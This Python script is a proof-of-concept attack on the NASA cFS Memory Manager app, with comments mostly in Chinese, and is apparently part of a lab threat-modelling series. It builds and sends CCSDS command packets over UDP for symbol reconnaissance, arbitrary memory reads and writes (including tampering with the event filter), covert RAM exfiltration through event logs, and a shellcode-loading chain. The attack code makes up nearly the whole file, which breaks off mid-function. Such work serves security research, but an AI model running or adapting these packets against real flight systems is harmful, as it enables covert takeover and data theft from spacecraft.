#!/usr/bin/env python3
"""
POC-26 (CS-08): cFS MM (Memory Manager) Arbitrary R/W
POC-26 (CS-08): cFS 記憶體管理員任意位址讀寫

Target: cFS MM App (Memory Manager) — 標準 NASA cFS Mission Bundle 之一
        透過 CCSDS UDP 1234 (CI_LAB) 注入

MITRE ATT&CK:
  T1059      (Command and Scripting Interpreter — 衛星 shell)
  T1027      (Obfuscated Files or Information — DUMP_IN_EVENT 偷藏)
  T1565.001  (Stored Data Manipulation — POKE)
  T1003      (OS Credential Dumping — RAM 內金鑰)
SPARTA v3.1:
  EX-0001.01 (Code Execution Spoofed Command)
  EXF-0008   (Out-of-Band Communication Channel)

Threat Model Reference: CFS_APT_THREAT_MODEL.md
  T-009: MM_PEEK_CC 任意 RAM 讀取
  T-010: MM_POKE_CC 任意 RAM 寫入
  T-011: MM_LOAD_MEM_FROM_FILE 載入 shellcode
  T-050: MM_PEEK 整個 cFE RAM exfil
  T-055: MM_DUMP_IN_EVENT covert channel

Background — 為什麼 MM 是 APT 等級 ★★★★★ 的攻擊面
================================================================
MM (Memory Manager) 是 NASA cFS Mission Bundle 的標準 App，
設計目的就是讓地面站讀寫衛星 RAM。

設計用途：
  - 維運期間檢查/修補記憶體錯誤
  - SEU（單事件翻轉）後的記憶體重整
  - 程式碼修補（in-flight patches）

APT 視角：
  - 不需任何漏洞 — MM 完全按設計運作
  - 無 ACL — 任何能注入 CCSDS 指令的攻擊者均可呼叫
  - PEEK_CC：任意位址讀取（最大 ~256 bytes/cmd）
  - POKE_CC：任意位址寫入
  - DUMP_IN_EVENT_CC：把 RAM 內容編入 EVS event text → covert channel
  - LOAD_MEM_FROM_FILE_CC：從 /cf/ 檔案載入 shellcode 至 RAM

完整 RCE 等級提升（與其他 PoC 結合）：
  POC-26 (CS-08) MM PEEK/POKE       <- 本 PoC
       |
       +---> POC-27 (CS-15) CDS Implant   (POKE 至 CDS region)
       +---> POC-28 (CS-13) ES_START_APP  (POKE shellcode + 載入)
       +---> POC-29 (CS-18) CS Bypass     (POKE .text + RECOMPUTE_BASELINE)

MM 結構（從公開 NASA MM v2.5.0 規格）
================================================================
MM_CMD_MID = 0x1888  (mission-specific, 預設值)

CC 值（mm_msgdefs.h）：
  MM_NOOP_CC                              = 0
  MM_RESET_COUNTERS_CC                    = 1
  MM_PEEK_CC                              = 2   <- 任意讀
  MM_POKE_CC                              = 3   <- 任意寫
  MM_LOAD_MEM_WID_INTERRUPTS_DISABLED_CC  = 4   <- atomic 寫
  MM_LOAD_MEM_FROM_FILE_CC                = 5   <- 從檔案載入
  MM_DUMP_MEM_TO_FILE_CC                  = 6   <- dump 至檔案
  MM_DUMP_IN_EVENT_CC                     = 7   <- 內嵌入 event text
  MM_FILL_MEM_CC                          = 8   <- 清零 / 填充
  MM_LOOKUP_SYM_CC                        = 9   <- 符號表查詢
  MM_SYMTBL_TO_FILE_CC                    = 10  <- 整個符號表外洩
  MM_ENABLE_EEPROM_WRITE_CC               = 11
  MM_DISABLE_EEPROM_WRITE_CC              = 12

MM_SymAddr_t 結構（72 bytes on x86_64）：
  cpuaddr Offset;            // 8 bytes (uintptr_t)
  char SymName[64];          // OS_MAX_SYM_LEN

PEEK Payload（80 bytes）：
  uint8 DataSize;            // 8/16/32 bits
  uint8 MemType;             // 1=RAM, 2=EEPROM, 3=MEM8, 4=MEM16, 5=MEM32
  uint16 NumOfBytes;         // for block reads
  uint32 Crc;                // 0 OK
  MM_SymAddr_t SrcSymAddress; // 72 bytes

POKE Payload（80 bytes）：
  uint8 DataSize;
  uint8 MemType;
  uint16 Padding;
  uint32 Data;               // value to write
  MM_SymAddr_t DestSymAddress;

DUMP_IN_EVENT Payload（同 PEEK）：
  - 最多 49 bytes per event（被嵌入 EVS event text）
  - Covert channel：資料藏在 event log → 不被傳統流量分析察覺

LOOKUP_SYM Payload（68 bytes）：
  char SymName[64];          // 要查詢的符號名稱
  cpuaddr Offset;            // 加上此 offset 的結果
"""

import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import time
from datetime import datetime, timezone

# ─────────────────────────────────────────────
# CCSDS / cFE constants
# ─────────────────────────────────────────────
# MM_CMD_MID — 各 mission 可調，這裡用最常見預設值
MM_CMD_MID_DEFAULT  = 0x1888
MM_CMD_MID_ALT      = 0x188C   # 部分 mission 設定

# MM Command Codes
MM_NOOP_CC                             = 0
MM_RESET_COUNTERS_CC                   = 1
MM_PEEK_CC                             = 2
MM_POKE_CC                             = 3
MM_LOAD_MEM_WID_INTERRUPTS_DISABLED_CC = 4
MM_LOAD_MEM_FROM_FILE_CC               = 5
MM_DUMP_MEM_TO_FILE_CC                 = 6
MM_DUMP_IN_EVENT_CC                    = 7
MM_FILL_MEM_CC                         = 8
MM_LOOKUP_SYM_CC                       = 9
MM_SYMTBL_TO_FILE_CC                   = 10
MM_ENABLE_EEPROM_WRITE_CC              = 11
MM_DISABLE_EEPROM_WRITE_CC             = 12

# MM Memory Types
MM_MEM_RAM    = 1
MM_MEM_EEPROM = 2
MM_MEM_MEM8   = 3
MM_MEM_MEM16  = 4
MM_MEM_MEM32  = 5

# MM Data Sizes for PEEK/POKE
MM_BYTE_BIT  = 8
MM_WORD_BIT  = 16
MM_DWORD_BIT = 32

# Struct sizes
SYM_ADDR_SIZE   = 72   # cpuaddr(8) + SymName[64]
OS_MAX_SYM_LEN  = 64
PEEK_PAYLOAD    = 80   # uint8+uint8+uint16+uint32 + SYM_ADDR_SIZE
POKE_PAYLOAD    = 80   # uint8+uint8+uint16+uint32 + SYM_ADDR_SIZE
LOOKUP_PAYLOAD  = 68   # SymName[64] + cpuaddr(4? → padded to 8)
FILE_PATH_LEN   = 64   # OS_MAX_PATH_LEN in MM

# CI_LAB tunnelling port
CI_LAB_PORT = 1234

# Secondary header sequence count start
_seq_counter = 0xC000   # sequence flags=11 (standalone), count=0

# ─────────────────────────────────────────────
# Interesting cFE symbols to probe
# ─────────────────────────────────────────────
INTERESTING_SYMBOLS = [
    # cFE Executive Services
    ("CFE_ES_Global",          0, "ES 全域狀態結構 — 含 AppTable/TaskTable"),
    ("CFE_ES_TaskData",        0, "ES 任務資料 — 含 RunStatus/RestartType"),
    # Event Services
    ("CFE_EVS_Global",         0, "EVS 全域 — 含 filter table 指標"),
    # Software Bus
    ("CFE_SB_Global",          0, "SB 全域 — 含 routing table"),
    # Table Services
    ("CFE_TBL_TaskData",       0, "TBL 任務資料 — 含 registry"),
    # MM App 自身狀態
    ("MM_AppData",             0, "MM App 狀態 — 含 cmd/err 計數器"),
    # Checksum App (for CS bypass)
    ("CS_AppData",             0, "CS App 狀態 — 含 checksum table"),
    # OSAL
    ("OS_TaskTable",           0, "OSAL 任務表 — 所有 thread context"),
]

# ─────────────────────────────────────────────
# CCSDS packet builder
# ─────────────────────────────────────────────

def _next_seq() -> int:
    global _seq_counter
    val = _seq_counter
    _seq_counter = (_seq_counter & 0xC000) | ((_seq_counter + 1) & 0x3FFF)
    return val


def build_ccsds_cmd(mid: int, cc: int, payload: bytes) -> bytes:
    """
    Build a CCSDS telecommand packet (primary + secondary header + payload).

    Primary header (6 bytes):
      [0-1] Stream ID = MID  (version=0, type=1 cmd, sec_hdr=1 → top nibble 0x18 for cmd)
      [2-3] Sequence flags=11 (standalone), seq count
      [4-5] Packet Data Length = len(secondary+payload) - 1

    Secondary header (2 bytes):
      [0]   CC (command code)
      [1]   Checksum (ones-complement of all secondary+payload bytes except this byte)

    Note: CI_LAB accepts checksum=0 in most configurations; we compute proper checksum.
    """
    sec_hdr = bytearray(2)
    sec_hdr[0] = cc & 0xFF
    sec_hdr[1] = 0x00   # placeholder

    data = bytes(sec_hdr) + payload

    # Compute ones-complement checksum over sec_hdr+payload
    # Per cFE: sum all bytes XOR = 0xFF (initial value 0xFF then XOR each byte)
    cksum = 0xFF
    for b in data:
        cksum ^= b
    data = bytes([data[0], cksum]) + data[2:]

    pkt_data_len = len(data) - 1   # per CCSDS: length field = data length - 1
    seq = _next_seq()

    primary = struct.pack(">BBBBBB",
        (mid >> 8) & 0xFF,
        mid & 0xFF,
        (seq >> 8) & 0xFF,
        seq & 0xFF,
        (pkt_data_len >> 8) & 0xFF,
        pkt_data_len & 0xFF,
    )
    return primary + data


# ─────────────────────────────────────────────
# MM payload builders
# ─────────────────────────────────────────────

def build_sym_addr(offset: int, sym_name: str = "") -> bytes:
    """
    Build MM_SymAddr_t (72 bytes):
      cpuaddr Offset  : 8 bytes LE (uintptr_t on x86_64)
      char SymName[64]: null-terminated, zero-padded
    """
    name_bytes = sym_name.encode("ascii", errors="replace")[:OS_MAX_SYM_LEN - 1]
    name_field = name_bytes.ljust(OS_MAX_SYM_LEN, b"\x00")
    return struct.pack("<Q", offset) + name_field


def build_peek_payload(address: int, sym_name: str = "",
                       data_size: int = MM_BYTE_BIT,
                       num_bytes: int = 1,
                       mem_type: int = MM_MEM_RAM) -> bytes:
    """
    PEEK payload (80 bytes):
      uint8  DataSize   1
      uint8  MemType    1
      uint16 NumOfBytes 2
      uint32 Crc        4
      MM_SymAddr_t      72
    Total = 80
    """
    sym = build_sym_addr(address, sym_name)
    return struct.pack("<BBHI", data_size, mem_type, num_bytes, 0) + sym


def build_poke_payload(address: int, value: int, sym_name: str = "",
                       data_size: int = MM_DWORD_BIT,
                       mem_type: int = MM_MEM_RAM) -> bytes:
    """
    POKE payload (80 bytes):
      uint8  DataSize   1
      uint8  MemType    1
      uint16 Padding    2
      uint32 Data       4
      MM_SymAddr_t      72
    Total = 80
    """
    sym = build_sym_addr(address, sym_name)
    return struct.pack("<BBHI", data_size, mem_type, 0, value & 0xFFFFFFFF) + sym


def build_dump_in_event_payload(address: int, num_bytes: int = 16,
                                sym_name: str = "",
                                mem_type: int = MM_MEM_RAM) -> bytes:
    """
    DUMP_IN_EVENT payload (same layout as PEEK):
    num_bytes must be <= 49 (MM internal limit for EVS event text).
    APT use: up to 49 bytes per event → covert RAM exfiltration via event log.
    """
    num_bytes = min(num_bytes, 49)
    sym = build_sym_addr(address, sym_name)
    return struct.pack("<BBHI", MM_BYTE_BIT, mem_type, num_bytes, 0) + sym


def build_lookup_sym_payload(sym_name: str, offset: int = 0) -> bytes:
    """
    LOOKUP_SYM payload (68 bytes):
      char    SymName[64]  64
      cpuaddr Offset        8  (padded/aligned; MM source shows uint32 in some versions)

    We encode as 64 bytes name + 4 bytes offset (uint32) = 68.
    On 64-bit builds some versions use cpuaddr=8, making it 72.
    We send 72 to be safe (extra 4 bytes ignored).
    """
    name_bytes = sym_name.encode("ascii", errors="replace")[:OS_MAX_SYM_LEN - 1]
    name_field = name_bytes.ljust(OS_MAX_SYM_LEN, b"\x00")
    # Use 8-byte cpuaddr for 64-bit compatibility
    return name_field + struct.pack("<Q", offset)


def build_load_from_file_payload(file_path: str) -> bytes:
    """
    LOAD_MEM_FROM_FILE payload (64 bytes — just the file path):
      char FileName[OS_MAX_PATH_LEN]  — null-terminated path in /cf/ filesystem
    MM will open the file, parse MM_LoadDumpFileHeader, then memcpy into dest address.
    """
    path_bytes = file_path.encode("ascii", errors="replace")[:FILE_PATH_LEN - 1]
    return path_bytes.ljust(FILE_PATH_LEN, b"\x00")


def build_noop_payload() -> bytes:
    return b""


# ─────────────────────────────────────────────
# Network helpers
# ─────────────────────────────────────────────

def send_udp(host: str, port: int, pkt: bytes, verbose: bool = True,
             label: str = "") -> None:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.sendto(pkt, (host, port))
    if verbose:
        print(f"    [UDP→{host}:{port}] {label} ({len(pkt)}B) "
              f"hex={pkt[:16].hex()}...")


def read_evs_log(container: str, lines: int = 200) -> str:
    """Read cFE EVS log from container (works for Draco RAM-disk layout)."""
    cmd = (
        f"docker exec {container} sh -c "
        f"\"strings /ram/cfe_evs.log 2>/dev/null || "
        f"cat /tmp/cfe_evs_log.txt 2>/dev/null || "
        f"docker logs {container} 2>&1\""
    )
    try:
        result = subprocess.run(
            cmd, shell=True, capture_output=True, text=True, timeout=10
        )
        return result.stdout + result.stderr
    except Exception as e:
        return f"[evs_log error: {e}]"


def get_evs_log_size(container: str) -> int:
    """Return docker log line count as EVS activity proxy (EVS not auto-written to /ram/)."""
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", "500", container],
            capture_output=True, text=True, timeout=10
        )
        return len((r.stdout + r.stderr).splitlines())
    except Exception:
        return 0


def check_mm_in_evs(container: str) -> bool:
    """Return True if EVS log contains evidence of MM App registration."""
    log = read_evs_log(container, lines=500)
    signals = ["MM_APP", "MM App", "Memory Manager", "mm_app", "MM_Init"]
    for sig in signals:
        if sig in log:
            return True
    return False


def check_mm_response(container: str, before_size: int, after_size: int,
                      mid: int) -> dict:
    """
    Heuristic: if log grew after sending MM NOOP, MM is likely responding.
    Also scan for MM-specific event strings.
    """
    log = read_evs_log(container)
    grew = after_size > before_size
    has_mm_string = any(s in log for s in ["MM_", "Memory Mgr", "MemMgr"])
    return {
        "mid": hex(mid),
        "log_grew": grew,
        "log_delta": after_size - before_size,
        "mm_string_found": has_mm_string,
        "likely_active": grew or has_mm_string,
    }


# ─────────────────────────────────────────────
# Phase A — Audit: Is MM deployed?
# ─────────────────────────────────────────────

def phase_a_audit(args, results: dict) -> bool:
    """
    Probe candidate MM_CMD_MIDs with NOOP.
    Returns True if MM appears to be running.

    Even if MM is NOT deployed in this Draco bundle, we document the
    attack chain so operators know the risk when MM IS loaded.
    """
    print("\n[Phase A] MM 部署審計 — 探測 MM_CMD_MID")
    print("=" * 60)
    print("  探測 MIDs:", [hex(m) for m in [args.mm_mid, MM_CMD_MID_ALT]])
    print("  注意：Draco 預設 bundle 不含 MM；")
    print("        若未偵測到 MM 將繼續記錄攻擊方法。")

    candidates = [args.mm_mid]
    if args.mm_mid != MM_CMD_MID_ALT:
        candidates.append(MM_CMD_MID_ALT)

    # Check EVS log before probing
    pre_evs = read_evs_log(args.cfs_container)
    pre_size = get_evs_log_size(args.cfs_container)
    mm_pre_registered = check_mm_in_evs(args.cfs_container)

    print(f"  EVS log size before: {pre_size} bytes")
    print(f"  MM pre-registered in EVS: {mm_pre_registered}")

    found_mid = None
    probe_results = []

    for mid in candidates:
        print(f"\n  -> Probing MID {hex(mid)} with MM_NOOP_CC...")
        pkt = build_ccsds_cmd(mid, MM_NOOP_CC, build_noop_payload())
        before = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose, label=f"MM_NOOP MID={hex(mid)}")
        time.sleep(0.5)
        after = get_evs_log_size(args.cfs_container)

        probe_info = check_mm_response(args.cfs_container, before, after, mid)
        probe_results.append(probe_info)

        if probe_info["likely_active"] and found_mid is None:
            found_mid = mid
            print(f"  [+] MM 可能在 MID {hex(mid)} 運行！")
        else:
            print(f"  [-] MID {hex(mid)}: log_delta={probe_info['log_delta']}B, "
                  f"mm_string={probe_info['mm_string_found']}")

    # Final verdict
    mm_active = mm_pre_registered or (found_mid is not None)
    active_mid = found_mid if found_mid else args.mm_mid  # use configured MID anyway

    if mm_active:
        print(f"\n  [★] MM App 已確認部署，使用 MID={hex(active_mid)}")
    else:
        print("\n  [!] MM App 未偵測到（Draco 預設未包含）")
        print("      繼續執行以記錄完整攻擊方法 + 所有封包樣本")
        print("      部署 MM 的 mission 將直接面臨以下所有威脅")

    results["phase_a"] = {
        "mm_pre_registered": mm_pre_registered,
        "probe_results": probe_results,
        "found_mid": hex(found_mid) if found_mid else None,
        "active_mid": hex(active_mid),
        "mm_active": mm_active,
        "evs_pre_size": pre_size,
    }

    # Update the MID we'll use for subsequent phases
    args._active_mid = active_mid
    args._mm_active = mm_active
    return mm_active


# ─────────────────────────────────────────────
# Phase B — LOOKUP_SYM: Symbol table reconnaissance
# ─────────────────────────────────────────────

def phase_b_lookup_sym(args, results: dict) -> None:
    """
    Use MM_LOOKUP_SYM_CC to resolve cFE symbol addresses.
    Response appears in MM telemetry / EVS event.
    APT value: obtain exact RAM layout for targeted PEEK/POKE.
    """
    print("\n[Phase B] LOOKUP_SYM — 符號表偵察")
    print("=" * 60)
    print("  威脅：MM 可解析 OSAL 符號表 → 無需 ASLR bypass")
    print("  效果：取得目標符號的精確 RAM 位址")

    mid = args._active_mid
    sym_results = []

    for sym_name, offset, description in INTERESTING_SYMBOLS:
        print(f"\n  -> LOOKUP_SYM '{sym_name}' + offset={hex(offset)}")
        print(f"     ({description})")

        payload = build_lookup_sym_payload(sym_name, offset)
        pkt = build_ccsds_cmd(mid, MM_LOOKUP_SYM_CC, payload)
        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose, label=f"LOOKUP_SYM={sym_name}")
        time.sleep(0.3)

        # Check EVS for response (MM publishes resolved address in event)
        post_log = read_evs_log(args.cfs_container, lines=50)
        post_size = get_evs_log_size(args.cfs_container)

        # Parse resolved address from log if possible
        resolved_addr = None
        for line in post_log.split("\n"):
            if sym_name in line and ("0x" in line or "Addr" in line.lower()):
                # Attempt to extract hex address
                import re
                addrs = re.findall(r"0x[0-9A-Fa-f]{6,16}", line)
                if addrs:
                    resolved_addr = addrs[-1]
                    break

        sym_result = {
            "symbol": sym_name,
            "offset": offset,
            "description": description,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "log_delta": post_size - pre_size,
            "resolved_addr": resolved_addr,
        }
        sym_results.append(sym_result)

        if resolved_addr:
            print(f"  [+] 解析位址: {resolved_addr}")
        else:
            print(f"  [?] 無法從 EVS 解析（可能需要 MM HK 遙測接收）")
            print(f"  [i] 封包已傳送: {pkt.hex()}")

    results["phase_b"] = {
        "symbols_probed": len(INTERESTING_SYMBOLS),
        "results": sym_results,
    }
    print(f"\n  [Phase B] 完成：探測 {len(INTERESTING_SYMBOLS)} 個符號")


# ─────────────────────────────────────────────
# Phase C — PEEK: 任意位址讀取
# ─────────────────────────────────────────────

def phase_c_peek(args, results: dict) -> None:
    """
    Demonstrate MM_PEEK_CC arbitrary read capability.
    Targets:
      1. Symbol-based read (CFE_ES_TaskData via SymName)
      2. Direct address read (cFE static regions based on typical load addresses)
      3. Bulk sequential read (walk memory map)
    """
    print("\n[Phase C] PEEK — 任意位址讀取")
    print("=" * 60)
    print("  威脅模型：T-009 / T-050")
    print("  MM PEEK 不需任何漏洞 — 這是 MM 的設計功能")

    mid = args._active_mid
    peek_results = []

    # Target 1: Symbol-based PEEK (SymName = "CFE_ES_Global", offset = 0)
    peek_targets = [
        # (address, sym_name, num_bytes, description)
        (0,    "CFE_ES_Global",   32, "ES 全域結構頭 32 bytes"),
        (0,    "CFE_EVS_Global",  32, "EVS 全域結構頭 32 bytes"),
        (0,    "CFE_SB_Global",   32, "SB 全域結構頭 32 bytes"),
        (0,    "MM_AppData",      32, "MM App 自身狀態"),
    ]

    # Target 2: Direct address reads (typical Draco x86_64 load regions)
    # cFS typically loads at 0x400000+ on Linux; /cf/ filesystem often near 0x7f..
    # We demonstrate with safe-looking addresses; actual mission would use Phase B results
    direct_targets = [
        # (address, sym_name, num_bytes, description)
        (0x00400000, "", 16, "典型 ELF 載入基址附近（示範）"),
        (0x00600000, "", 16, "典型 .data 區域（示範）"),
    ]

    all_peek_targets = peek_targets + (direct_targets if args.peek_direct else [])

    for addr, sym, num_bytes, desc in all_peek_targets:
        print(f"\n  -> PEEK addr={hex(addr)} sym='{sym}' bytes={num_bytes}")
        print(f"     ({desc})")

        payload = build_peek_payload(
            address=addr,
            sym_name=sym,
            data_size=MM_BYTE_BIT,
            num_bytes=num_bytes,
            mem_type=MM_MEM_RAM
        )
        pkt = build_ccsds_cmd(mid, MM_PEEK_CC, payload)

        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose,
                 label=f"MM_PEEK sym={sym or hex(addr)}")
        time.sleep(0.3)
        post_size = get_evs_log_size(args.cfs_container)

        peek_result = {
            "address": hex(addr),
            "sym_name": sym,
            "num_bytes": num_bytes,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "log_delta": post_size - pre_size,
        }
        peek_results.append(peek_result)

        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        print(f"  [i] EVS log delta: {post_size - pre_size} bytes")
        if post_size > pre_size:
            print(f"  [+] EVS 有新輸出 → MM PEEK 有回應")

    # Phase C.2 — Sequential memory walk (APT RAM exfil simulation)
    if args.mem_walk:
        print(f"\n  [Phase C.2] 連續記憶體掃描（模擬 T-050 RAM Exfil）")
        print(f"  掃描範圍: {hex(args.walk_start)} ~ {hex(args.walk_end)}, "
              f"步進={hex(args.walk_step)}")
        walk_results = []
        addr = args.walk_start
        walk_count = 0
        while addr < args.walk_end:
            payload = build_peek_payload(
                address=addr, sym_name="",
                data_size=MM_BYTE_BIT, num_bytes=min(32, args.walk_step),
                mem_type=MM_MEM_RAM
            )
            pkt = build_ccsds_cmd(mid, MM_PEEK_CC, payload)
            send_udp(args.cfs_host, args.ci_port, pkt,
                     verbose=False, label=f"walk@{hex(addr)}")
            walk_results.append({"addr": hex(addr), "pkt_hex": pkt.hex()})
            addr += args.walk_step
            walk_count += 1
            time.sleep(0.05)  # 20 pkts/s rate
        print(f"  [+] Walk 完成：發送 {walk_count} 個 PEEK 封包")
        peek_results.append({"walk": walk_results})

    results["phase_c"] = {
        "peek_count": len(all_peek_targets),
        "results": peek_results,
    }
    print(f"\n  [Phase C] 完成：發送 {len(all_peek_targets)} 個 PEEK 指令")


# ─────────────────────────────────────────────
# Phase D — POKE: 任意位址寫入
# ─────────────────────────────────────────────

def phase_d_poke(args, results: dict) -> None:
    """
    Demonstrate MM_POKE_CC arbitrary write capability.

    SAFETY: Default target is MM_AppData.CmdCounter (offset +0) — writing this
    field only resets MM's own counter; it does NOT affect spacecraft operation.
    Override with --poke-addr and --poke-value for advanced testing.

    APT uses:
      - POKE EVS filter table → bypass detection (complement POC-25)
      - POKE CS baseline → bypass checksum (POC-29 prerequisite)
      - POKE function pointer → RCE (combined with POC-28)
      - POKE CDS region → persistence (POC-27 prerequisite)
    """
    print("\n[Phase D] POKE — 任意位址寫入")
    print("=" * 60)
    print("  威脅模型：T-010 / T-055")
    print("  APT 用途：EVS filter bypass / CS checksum manipulation / RCE prep")

    mid = args._active_mid
    poke_results = []

    # Safe demonstration targets
    safe_pokes = [
        # (address, sym_name, value, data_size, description, safe)
        (0, "MM_AppData", 0x00000000, MM_DWORD_BIT,
         "MM CmdCounter 清零（安全示範）", True),
    ]

    # Advanced POKE targets (for --aggressive mode)
    # These demonstrate the full threat; use only in isolated lab
    apt_pokes = [
        # EVS filter table bypass — writes 0xFFFF mask to first EVS filter slot
        # In a real mission this would require knowing exact EVS filter table addr
        (0, "CFE_EVS_Global", 0x0000FFFF, MM_DWORD_BIT,
         "EVS Filter table 竄改示範（需精確 offset）", False),
    ]

    target_pokes = safe_pokes
    if args.aggressive:
        target_pokes = safe_pokes + apt_pokes
        print("  [!] Aggressive 模式：包含 EVS bypass POKE 示範")

    # Custom POKE from CLI args
    if args.poke_addr is not None:
        custom = (args.poke_addr, "", args.poke_value, MM_DWORD_BIT,
                  f"CLI 自訂 POKE addr={hex(args.poke_addr)}", True)
        target_pokes = [custom]
        print(f"  [!] 使用自訂 POKE: addr={hex(args.poke_addr)} "
              f"value={hex(args.poke_value)}")

    for addr, sym, value, data_size, desc, safe in target_pokes:
        safety_tag = "[SAFE]" if safe else "[LAB-ONLY]"
        print(f"\n  -> POKE {safety_tag} addr={hex(addr)} sym='{sym}' "
              f"value={hex(value)}")
        print(f"     ({desc})")

        payload = build_poke_payload(
            address=addr,
            value=value,
            sym_name=sym,
            data_size=data_size,
            mem_type=MM_MEM_RAM
        )
        pkt = build_ccsds_cmd(mid, MM_POKE_CC, payload)

        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose,
                 label=f"MM_POKE {sym or hex(addr)}={hex(value)}")
        time.sleep(0.5)
        post_size = get_evs_log_size(args.cfs_container)

        poke_result = {
            "address": hex(addr),
            "sym_name": sym,
            "value": hex(value),
            "data_size": data_size,
            "description": desc,
            "safe": safe,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "log_delta": post_size - pre_size,
        }
        poke_results.append(poke_result)

        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        if post_size > pre_size:
            print(f"  [+] EVS 有新輸出 → MM POKE 有回應 (delta={post_size-pre_size}B)")

    results["phase_d"] = {
        "poke_count": len(target_pokes),
        "results": poke_results,
    }
    print(f"\n  [Phase D] 完成：發送 {len(target_pokes)} 個 POKE 指令")


# ─────────────────────────────────────────────
# Phase E — DUMP_IN_EVENT: Covert channel
# ─────────────────────────────────────────────

def phase_e_dump_in_event(args, results: dict) -> None:
    """
    DUMP_IN_EVENT_CC covert exfiltration channel.

    MM embeds up to 49 bytes of RAM content into EVS event text.
    The event is logged as INFO level — appears as normal operational log.
    If attacker has EVS log access (via TO_LAB telemetry or POC-19 hijack),
    they can reconstruct arbitrary memory regions without any network-visible
    pattern beyond normal telemetry.

    This is T-055 in threat model: 'DUMP_IN_EVENT Covert Channel'.

    Each event encodes bytes as hex pairs in the event message string.
    Example EVS output:
      "MM Dump in Event: 48 65 6c 6c 6f 20 57 6f 72 6c 64 ..."
    """
    print("\n[Phase E] DUMP_IN_EVENT — Covert Channel 示範")
    print("=" * 60)
    print("  威脅模型：T-055 / T-027 (MITRE Obfuscated Exfil)")
    print("  每個 EVS event 攜帶最多 49 bytes RAM 內容")
    print("  資料藏在正常遙測流 → 傳統流量分析無法察覺")

    mid = args._active_mid
    dump_results = []

    # Covert dump targets
    covert_targets = [
        # (address, sym_name, num_bytes, description)
        (0, "CFE_ES_Global",  49, "ES 全域結構前 49B (可能含版本/任務名稱)"),
        (0, "CFE_EVS_Global", 49, "EVS 全域前 49B"),
        (49, "CFE_ES_Global", 49, "ES 全域 offset 49 (第二塊)"),
    ]

    for addr, sym, num_bytes, desc in covert_targets:
        print(f"\n  -> DUMP_IN_EVENT addr={hex(addr)} sym='{sym}' bytes={num_bytes}")
        print(f"     ({desc})")

        payload = build_dump_in_event_payload(
            address=addr,
            num_bytes=num_bytes,
            sym_name=sym,
            mem_type=MM_MEM_RAM
        )
        pkt = build_ccsds_cmd(mid, MM_DUMP_IN_EVENT_CC, payload)

        pre_size = get_evs_log_size(args.cfs_container)
        send_udp(args.cfs_host, args.ci_port, pkt,
                 verbose=args.verbose,
                 label=f"MM_DUMP_IN_EVENT sym={sym or hex(addr)}")
        time.sleep(0.5)

        # Read EVS for the embedded data
        post_log_lines = read_evs_log(args.cfs_container, lines=30)
        post_size = get_evs_log_size(args.cfs_container)

        extracted_hex = None
        for line in reversed(post_log_lines.split("\n")):
            if "Dump" in line and (":" in line or "MM" in line):
                extracted_hex = line.strip()
                break

        dump_result = {
            "address": hex(addr),
            "sym_name": sym,
            "num_bytes": num_bytes,
            "description": desc,
            "pkt_hex": pkt.hex(),
            "pkt_len": len(pkt),
            "log_delta": post_size - pre_size,
            "extracted_event_line": extracted_hex,
        }
        dump_results.append(dump_result)

        print(f"  [i] 封包 ({len(pkt)}B): {pkt.hex()}")
        if extracted_hex:
            print(f"  [+] EVS event 攜帶資料: {extracted_hex[:80]}...")
        elif post_size > pre_size:
            print(f"  [+] EVS 有新輸出 (delta={post_size-pre_size}B)")

    # APT reconstruction note
    print("\n  [APT 說明] 完整 RAM exfil 流程：")
    print("  1. 每次 DUMP_IN_EVENT 取 49 bytes")
    print("  2. 連續發送：offset=0, 49, 98, ... → 重建整個結構")
    print("  3. EVS event 被 TO_LAB 包進 HK telemetry → 正常遙測流")
    print("  4. 若先執行 POC-25 EVS Silent Mode + POC-19 hijack：")
    print("     攻擊者控制 TO_LAB 輸出目的地 + 屏蔽 MM 的 EVS IoC → 完全隱形")

    results["phase_e"] = {
        "dump_count": len(covert_targets),
        "results": dump_results,
        "max_bytes_per_event": 49,
        "covert_channel_confirmed": any(
            r["log_delta"] > 0 for r in dump_results
        ),
    }
    print(f"\n  [Phase E] 完成：{len(covert_targets)} 次 DUMP_IN_EVENT 示範")


# ─────────────────────────────────────────────
# Phase F — LOAD_MEM_FROM_FILE: Shellcode delivery
# ─────────────────────────────────────────────

def phase_f_load_from_file(args, results: dict) -> None:
    """
    MM_LOAD_MEM_FROM_FILE_CC: Load arbitrary binary data from /cf/ into RAM.

    This is the final primitive for full RCE:
    1. Attacker uploads shellcode via CFDP (POC-30) to /cf/implant.bin
    2. MM LOAD_MEM_FROM_FILE loads it into a target address
    3. ES_START_APP or function pointer overwrite triggers execution

    The /cf/ filesystem is persistent across reboots (flash storage in real missions).
    MM file format (mm_load_dump_file.h):
      - CFE_FS_Header_t  (64 bytes)
      - MM_LoadDumpFileHeader_t:
          uint32 NumOfBytes
          uint32 Crc
          cpuaddr SymAddress.Offset
          char    SymAddress.SymName[64]

    This phase only sends the LOAD command pointing to a test path.
    It documents the complete chain without actually writing shellcode.
    """
    print("\n[Phase F] LOAD_MEM_FROM_FILE — Shellcode 投遞鏈示範")
    print("=" * 60)
    print("  威脅模型：T-011 / T-012")
    print("  完整 RCE 鏈：CFDP upload → MM LOAD → ES 執行")
    print("  注意：本 PoC 僅記錄封包格式，不實際上傳 shellcode")

    mid = args._active_mid

    # Target file paths that would exist in a real mission
    file_targets = [
        ("/cf/test_payload.bin",      "標準 /cf/ 測試檔（安全路徑）"),
        ("/cf/mm_load_test.bin",      "MM 官方測試用路徑"),
        ("/cf/implant.bin",           "APT implant 路徑（示範）"),
        ("/tmp/shellcode.bin",        "臨時目錄（某些 mission 可寫）"),
    ]

    load_results = []
